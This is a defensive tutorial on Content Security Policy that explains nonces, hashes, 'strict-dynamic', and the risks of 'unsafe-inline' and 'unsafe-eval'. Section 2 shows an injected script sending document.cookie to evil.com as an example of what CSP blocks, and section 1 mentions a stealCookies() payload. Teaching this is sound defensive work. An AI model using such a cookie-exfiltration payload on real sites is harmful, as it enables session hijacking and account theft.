# CSP Execution Hardening: Nonces & Hashes vs `'unsafe-inline'` / `'unsafe-eval'`

## 1. The Mental Model: VIP Wristbands, Fingerprints, and Propped-Open Doors

If CSP is the nightclub bouncer, **execution hardening** is how the bouncer decides whether an *inline* `<script>` or dynamic string-to-code call is legit or an XSS attacker wearing a fake mustache:

- **Nonce (`'nonce-...'`)** = A **single-use VIP wristband** stamped with a random cryptographic code *for this exact HTTP response*. Only scripts wearing that exact wristband get in.
- **Hash (`'sha256-...'`)** = A **biometric fingerprint** of a specific, unchanging script. If even one space or semicolon changes, the fingerprint fails and the script is tackled at the door.
- **`'unsafe-inline'`** = **Propping the back door open with a brick.** Any `<script>` tag or `onclick="..."` walks right in—including the one an attacker injected into your comment section.
- **`'unsafe-eval'`** = Letting anyone hand the DJ a **napkin with "run this code" written on it** (`eval()`, `new Function()`, `setTimeout("...")`).

> **💡 Aha! #1: Whitelisting domains alone doesn't stop inline XSS.**
> Even if you set `script-src 'self'`, an attacker who injects `<script>stealCookies()</script>` into your HTML doesn't need an external domain. That's why browsers **block all inline scripts by default** unless you explicitly allow them via a nonce, a hash, or `'unsafe-inline'`.

---

## 2. How Nonces Work Under the Hood

A **nonce** (*number used once*) must be:
1. Generated **per HTTP request** using a cryptographically secure random generator (at least 128 bits, base64-encoded).
2. Sent in the `Content-Security-Policy` header **and** placed on every trusted `<script nonce="...">` (or `<style nonce="...">`) tag in that response.

```http
Content-Security-Policy: script-src 'nonce-8fK2pQ9xLm4vZ1wR' 'strict-dynamic'
```

```html
<!-- ✅ Allowed: wristband matches the header -->
<script nonce="8fK2pQ9xLm4vZ1wR">
  window.__APP_CONFIG__ = { env: 'prod' };
</script>

<!-- ❌ Blocked: attacker injected this, has no idea what the random nonce is -->
<script>
  fetch('https://evil.com/steal?c=' + document.cookie);
</script>
```

> **⚠️ Gotcha: Caching HTML with a Nonce = Instant Security Failure!**
> If your CDN or Nginx caches the HTML response, **every user gets the exact same "random" nonce**. An attacker can just `curl` your page once, read the nonce, and use it in their XSS payload.
> - **Dynamic SSR / Backend:** Generate a fresh nonce per request and disable shared caching for that HTML.
> - **Static SPA (e.g., Angular on S3/Cloudflare):** You don't have a per-request server! Use **Hashes** instead (or a Cloudflare Worker/edge function to inject nonces).

> **💡 Aha! #2: Angular + Nonces (`CSP_NONCE` / `ngCspNonce`).**
> In Angular, set `ngCspNonce="your-nonce"` on your root `<app-root>` element (or provide the `CSP_NONCE` injection token). Angular will automatically stamp that nonce onto every runtime `<style>` tag it injects for component encapsulation!

---

## 3. How Hashes Work Under the Hood

A **hash** (`sha256-`, `sha384-`, or `sha512-`) is the base64-encoded cryptographic digest of the **exact text inside** `<script>...</script>` (not including the `<script>` tags themselves).

```http
Content-Security-Policy: script-src 'self' 'sha256-47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU='
```

```html
<!-- ✅ Allowed: exact match to the SHA-256 hash -->
<script>console.log('boot');</script>

<!-- ❌ Blocked: even a single extra space changes the hash! -->
<script> console.log('boot'); </script>
```

> **⚠️ Gotcha: Hashes are brittle for hand-edited scripts, awesome for build-time scripts.**
> Don't compute hashes by hand—one trailing newline will break it. Let your build tool (Webpack, Vite, Angular CLI, or a post-build script) compute and inject them automatically. Also, **hashes do NOT work for inline event handlers** (`onclick="..."`) unless you add `'unsafe-hashes'` (which is rarely what you want).

---

## 4. `'strict-dynamic'` — The Trust-Chain Multiplier

In modern apps, your main `<script nonce="...">` often dynamically loads other scripts (e.g., lazy-loaded chunks or analytics). Without `'strict-dynamic'`, you'd have to whitelist every single domain.

With `'strict-dynamic'`, **any script trusted by a nonce or hash can load additional scripts** without needing their domains in `script-src`:

```http
Content-Security-Policy: script-src 'nonce-8fK2pQ9xLm4vZ1wR' 'strict-dynamic' https: 'unsafe-inline'
```

Wait—why is `'unsafe-inline'` at the end of that example?!

> **💡 Aha! #3: The Backward-Compatibility Trick.**
> In CSP Level 2+, **if a nonce or hash is present, `'unsafe-inline'` is completely ignored** by modern browsers! Putting `'unsafe-inline'` at the end only acts as a fallback for ancient browsers that don't understand nonces, while modern browsers strictly enforce the nonce. (Same for `https:`—`'strict-dynamic'` ignores host allowlists in modern browsers.)

---

## 5. Why `'unsafe-inline'` and `'unsafe-eval'` Are Dangerous

### `'unsafe-inline'`
Allows **all** `<script>...</script>`, `javascript:alert(1)` URLs, and `onclick="..."` handlers. If your app has *any* HTML injection bug (e.g., unsanitized `innerHTML` or server-side template injection), `'unsafe-inline'` hands the attacker full XSS.

### `'unsafe-eval'`
Allows string-to-code execution:
```javascript
// All of these are BLOCKED unless 'unsafe-eval' is set:
eval('2 + 2');
new Function('return 42')();
setTimeout('console.log("hi")', 100);   // string arg = eval!
setInterval('doSomething()', 1000);     // string arg = eval!

// ✅ Always use function references instead:
setTimeout(() => console.log('hi'), 100);
```

> **⚠️ Gotcha: Legacy libraries & JIT templates.**
> Some older libraries (or AngularJS 1.x / uncompiled templates) use `new Function()` under the hood. Modern Angular (Ivy/AOT) compiles templates at build time, so **you do NOT need `'unsafe-eval'` in production Angular apps**.

---

## 6. Quick Comparison Table

| Mechanism | Security Level | Best For | Caching Friendly? | Classic Dev Trap |
| :--- | :---: | :--- | :---: | :--- |
| **`'nonce-...'`** | 🟢 High | SSR / Dynamic backends | ❌ No (must be per-request) | Caching the HTML with a static nonce |
| **`'sha256-...'`** | 🟢 High | Static SPAs / Build-time scripts | ✅ Yes | Whitespace/newline mismatch breaks it |
| **`'strict-dynamic'`** | 🟢 High | Apps with lazy chunks / 3rd-party loaders | Depends on root | Thinking it works without a nonce or hash |
| **`'unsafe-inline'`** | 🔴 Weak | Nothing in prod (only legacy fallback) | ✅ Yes | Thinking `script-src 'self' 'unsafe-inline'` stops XSS |
| **`'unsafe-eval'`** | 🔴 Weak | Legacy libs that call `eval()`/`new Function()` | ✅ Yes | Passing strings to `setTimeout("...")` |
